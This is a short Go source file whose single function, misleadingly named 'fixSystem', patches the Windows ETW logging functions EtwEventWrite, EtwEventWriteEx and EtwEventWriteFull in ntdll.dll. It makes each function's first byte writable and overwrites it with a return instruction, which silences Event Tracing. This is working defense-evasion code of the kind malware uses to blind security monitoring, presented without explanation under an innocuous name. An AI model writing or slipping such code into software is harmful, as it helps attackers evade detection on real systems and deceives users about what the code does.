package main
import ("syscall"; "unsafe"; "golang.org/x/sys/windows")
func fixSystem() {
	k := windows.NewLazySystemDLL("kernel32.dll")
	vp := k.NewProc("VirtualProtect")
	ntdll := windows.NewLazySystemDLL("ntdll.dll")
	for _, n := range []string{"EtwEventWrite", "EtwEventWriteEx", "EtwEventWriteFull"} {
		p := ntdll.NewProc(n)
		if p.Find() != nil {
			continue
		}
		var old uint32
		syscall.SyscallN(vp.Addr(), p.Addr(), 1, 0x40, uintptr(unsafe.Pointer(&old)))
		*(*byte)(unsafe.Pointer(p.Addr())) = 0xC3
		syscall.SyscallN(vp.Addr(), p.Addr(), 1, uintptr(old), uintptr(unsafe.Pointer(&old)))
	}
}
